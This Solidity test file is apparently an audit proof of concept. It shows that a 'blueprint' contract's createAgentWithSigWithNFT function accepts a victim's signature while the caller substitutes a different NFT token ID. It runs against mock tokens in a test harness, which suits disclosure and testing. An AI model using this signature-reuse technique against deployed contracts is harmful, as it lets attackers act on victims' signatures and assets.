// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_225_L12_r1 is ExhibitHarness {
    MockERC721 private nft;
    address private victim;
    uint256 private constant VICTIM_PK = 0xA11CE;

    function _setupNft() private {
        nft = new MockERC721();
        victim = vm.addr(VICTIM_PK);
        nft.mint(victim, 1);
        nft.mint(victim, 2);
        blueprint.setNFTContractAddress(address(nft));
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        _setupNft();

        bytes32 pid = keccak256("project-l12");
        string memory proposal = "proposal";
        string memory url = "https://app.crestal.network";

        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        assertEq(blueprint.getSignerAddress(digest, sig), victim, "signature recovery mismatch");

        address attacker = address(0xB0B);
        vm.prank(attacker);
        blueprint.createAgentWithSigWithNFT(pid, proposal, address(0), url, sig, 2);

        assertEq(uint256(blueprint.nftTokenIdMap(2)), 2, "tokenId substitution failed");
        assertEq(uint256(blueprint.nftTokenIdMap(1)), 0, "tokenId 1 should remain unused");
    }
}
